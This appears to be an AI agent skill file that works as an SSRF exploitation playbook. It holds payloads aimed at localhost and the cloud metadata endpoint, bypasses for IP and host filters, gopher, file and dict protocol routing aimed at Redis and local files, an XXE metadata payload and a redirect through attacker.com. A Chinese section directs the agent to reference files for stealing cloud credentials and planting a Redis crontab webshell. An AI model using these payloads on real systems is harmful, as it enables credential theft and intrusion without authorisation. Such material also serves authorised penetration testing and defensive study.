---
name: ssrf-server-side-request-forgery
description: >-
  SSRF playbook. Use when the server fetches URLs, resolves hostnames, imports remote content, or can be driven toward internal networks, cloud metadata, or secondary protocols.
---

# SKILL: Server-Side Request Forgery (SSRF) — Router

For real-world CVE chains, DNS Rebinding deep dives, K8s SSRF, gopher TCP injection recipes, and SSRF → Redis → RCE full exploitation, also load the companion [SCENARIOS.md](./SCENARIOS.md).

## 0. QUICK START

### First-pass payloads
```text
http://127.0.0.1/
http://localhost/
http://169.254.169.254/latest/meta-data/
http://[::1]/
http://127.1/
```

### Host validation bypass families

| Validation Type | Try |
|---|---|
| blocks `localhost` string | `127.0.0.1`, `127.1`, `[::1]` |
| blocks direct IP only | internal DNS name, decimal/octal/hex IP forms |
| allowlist by prefix | username part, subdomain confusion, redirect chain |
| follows redirects | benign external URL redirecting to internal target |
| parses once, fetches twice | mixed encoding or DNS rebinding style targets |

### Protocol routing

| Goal | Protocol / Target |
|---|---|
| cloud credentials | metadata HTTP endpoints |
| internal HTTP admin | `http://127.0.0.1:port/` |
| Redis / raw TCP style abuse | `gopher://` |
| local file read candidate | `file://` |
| dictionary / banner tests | `dict://` |

### SSRF + Filter bypass decision tree
```
SSRF parameter found?
├── Try http://169.254.169.254/ directly → blocked?
│   ├── Try decimal/hex/octal variants
│   ├── Try IPv6 variants [::ffff:169.254.169.254]
│   ├── Try DNS rebinding (nip.io, custom NS)
│   └── Try redirect: attacker.com → 169.254.169.254 (302)
│
├── Try http://127.0.0.1/ → blocked?
│   ├── Try 127.1 / 127.0.1 / 0x7f000001 / 2130706433
│   ├── Try localhost → might not be blocked
│   └── Try IPv6 [::1]
│
├── What protocols are allowed?
│   ├── dict:// → test Redis, Memcached
│   ├── gopher:// → full TCP data injection (target Redis/SMTP)
│   ├── file:// → local file read
│   └── sftp:// ldap:// ftp:// → network interactions
│
└── Blind SSRF → use Burp Collaborator
    └── DNS-only → use DNS rebinding or SSRF with OOB DNS
```

---

## 1. FINDING SSRF SURFACE

Look for **any parameter containing DNS names, IP addresses, or URLs**:
```
loc=           url=        path=         endpoint=
imageUrl=      dest=       redirect=     uri=
callback=      load=       file=         resource=
link=          src=        data=         ref=
```

**Less obvious SSRF vectors**:
- PDF/screenshot generation (URL to capture)
- Webhook configuration fields
- Import/export via URL (CSV import, RSS/Atom feeds)
- OAuth redirect URI (sometimes triggers server-side fetch)
- `X-Forwarded-Host` / `X-Real-IP` headers in proxy chains
- XML `DOCTYPE` with external entity (`file://`, `http://`)
- GraphQL `@link` directive (federation)
- Content-Type: `text/html` pages parsed for `<link>` preload headers

---

## 2. THE SSRF-FILTER MINDSET

From zseano's methodology: **if developers filter only `169.254.169.254` directly but not `http://169.254.169.254/latest/meta-data`** (full path), or forget about:
- IPv6 equivalents
- DNS names that resolve to internal IPs
- Redirect chains (server follows 302 to internal IP)

**Classic gap**: App filters `127.0.0.1` but not `127.1` or `[::1]` or `localhost`.

**Application-layer SSRF via XML** (when app parses XML):
```xml
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]>
<request>&xxe;</request>
```

---

## Reference 文件使用指南（按需读取）

**不要默认把所有 reference 全读一遍。** 先根据当前态势定位到最相关的 1-2 个文件，再 `read` 对应文件取细节。

| 场景 | 读取文件 | 触发条件 |
|------|----------|----------|
| 云厂商 metadata 全量端点目录 + IMDSv2 token 流程 | `references/cloud-metadata.md` | 目标命中云环境，需要取临时凭据/IMDSv2 绕过 |
| IP 过滤绕过变体（127.1 / 0x7f000001 / IPv6 映射 / DNS rebind） | `references/ip-bypass.md` | 直连 IP 被拦，需要进制/IPv6/DNS 变体绕过 |
| URL scheme 攻击 payload（file/dict/gopher/sftp/ldap/ftp + Redis Gopher RCE） | `references/url-scheme-attacks.md` | 需要构造非 HTTP 协议 payload 或 Redis crontab 写马 |
| 内网服务直击命令（Docker API / ES / Redis dict / Spring actuator） | `references/internal-service-exploitation.md` | 已确认 SSRF 入口，要打本地 127.0.0.1 上的具体服务 |
| 基础确认方法论 + Blind SSRF 探测流程（Collaborator/时序/错误差异） | `references/confirmation-methodology.md` | 需要确认 SSRF 是否成立或回盲场景拿证据 |
| WebLogic SSRF / DNS Rebinding TTL=0 / K8s CVE-2020-8555 / Gopherus 多服务 / 浏览器侧 rebinding / PDF 渲染 SSRF / URL parser 差异表 | `./SCENARIOS.md` | 需要 CVE 链、高级绕过、跨协议 gopher 工具生成、headless/PDF 渲染场景 |

多个场景可能同时存在（如确认成立后既要绕 IP 又要打 Redis），按需同时参考多个文件。SCENARIOS.md 是顶层 companion，与 `references/` 互补：references 收基础套路，SCENARIOS 收 CVE 与高级案例。
